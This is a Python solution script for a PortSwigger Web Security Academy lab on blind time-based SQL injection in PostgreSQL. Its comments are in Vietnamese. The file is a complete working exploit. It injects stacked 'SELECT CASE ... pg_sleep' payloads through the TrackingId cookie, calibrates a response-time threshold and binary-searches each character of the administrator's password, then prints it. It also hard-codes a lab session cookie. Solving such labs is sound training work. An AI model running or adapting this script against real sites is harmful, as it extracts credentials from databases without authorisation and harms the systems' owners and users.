#!/usr/bin/env python3
"""
PortSwigger - Blind SQL injection with time delays and information retrieval
(PostgreSQL).

Oracle = thoi gian phan hoi. Khi doan dung ky tu, dieu kien TRUE ->
pg_sleep(10) lam response tre ~10s. Doan sai -> pg_sleep(0) -> tra ve ngay.

Payload goc (URL-encoded) tiem vao cookie TrackingId:
  '%3BSELECT CASE WHEN (username='administrator'
     AND SUBSTRING(password,N,1)='x')
     THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--

Usage:
    python hehe.py
"""

import string
import time
from urllib.parse import quote

import requests

# ---- Config ---------------------------------------------------------------
HOST = "0ae700610398bf8c80ba3b6a000700ed.web-security-academy.net"
BASE_URL = f"https://{HOST}/login"
SESSION_COOKIE = "zD5lMsRHbVcKkOrZCiQT02KQSxmHVZc4"
TRACKING_PREFIX = "WsktzTNa8hWLamvq"   # gia tri TrackingId goc

PASSWORD_LEN = 20                       # da biet do dai = 20, bo qua buoc do
CHARSET = string.ascii_lowercase + string.digits
SLEEP_SECONDS = 10                      # khop voi pg_sleep(10) trong payload
REQUEST_TIMEOUT = SLEEP_SECONDS + 20
# Nguong duoc tinh dong trong calibrate(); gia tri nay chi la du phong
THRESHOLD = SLEEP_SECONDS / 2
# ---------------------------------------------------------------------------

session = requests.Session()
session.headers.update(
    {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
)


def build_cookie(payload: str) -> str:
    # URL-encode payload: dau ';' phai thanh %3B de khong bi coi la
    # dau ngan cach cookie; server se tu giai ma lai truoc khi ghep vao SQL.
    tracking = TRACKING_PREFIX + quote(payload, safe="")
    return f"TrackingId={tracking}; session={SESSION_COOKIE}"


def timed_request(sql_condition: str) -> float:
    """Gui 1 request, tra ve thoi gian phan hoi (giay)."""
    payload = (
        f"';SELECT CASE WHEN ({sql_condition}) "
        f"THEN pg_sleep({SLEEP_SECONDS}) ELSE pg_sleep(0) END FROM users--"
    )
    headers = {"Cookie": build_cookie(payload)}
    try:
        resp = session.get(BASE_URL, headers=headers, timeout=REQUEST_TIMEOUT)
        return resp.elapsed.total_seconds()
    except requests.exceptions.Timeout:
        return float(REQUEST_TIMEOUT)


def condition_true(sql_condition: str) -> bool:
    """TRUE neu response tre; xac nhan lai 1 lan de tranh blip mang."""
    if timed_request(sql_condition) <= THRESHOLD:
        return False
    # Nghi ngo la TRUE -> do lai lan nua de chac chan
    return timed_request(sql_condition) > THRESHOLD


def calibrate() -> None:
    """Warm-up + lay baseline voi dieu kien chac chan SAI, dat nguong dong."""
    global THRESHOLD
    print("[*] Warm-up + calibrate baseline...")
    timed_request("1=2")  # warm-up, bo qua ket qua (cold start)
    samples = [timed_request("1=2") for _ in range(3)]
    baseline = max(samples)
    THRESHOLD = baseline + SLEEP_SECONDS / 2
    print(f"    baseline (FALSE) ~ {baseline:.2f}s -> nguong = {THRESHOLD:.2f}s")
    # Kiem chung: mot pg_sleep that phai vuot nguong
    true_sample = timed_request("1=1")
    print(f"    kiem chung (TRUE) ~ {true_sample:.2f}s", end="")
    if true_sample <= THRESHOLD:
        print("  [!] CANH BAO: injection co the khong chay - kiem tra cookie/host")
    else:
        print("  OK")


def find_char(position: int) -> str:
    """Binary search tren ma ASCII (~7 request/ky tu)."""
    lo, hi = 32, 126  # vung ky tu in duoc
    while lo < hi:
        mid = (lo + hi) // 2
        cond = (
            f"username='administrator' "
            f"AND ASCII(SUBSTRING(password,{position},1)) > {mid}"
        )
        if condition_true(cond):  # ASCII > mid
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main() -> None:
    calibrate()

    length = PASSWORD_LEN
    print(f"[*] Do dai mat khau (co dinh): {length}")

    password = ""
    print("[*] Brute force tung ky tu...")
    for i in range(1, length + 1):
        t0 = time.time()
        ch = find_char(i)
        password += ch
        print(f"    [{i:02d}] = {ch!r}   -> {password}   ({time.time() - t0:.1f}s)")

    print("\n[+] Mat khau administrator:", password)


if __name__ == "__main__":
    main()
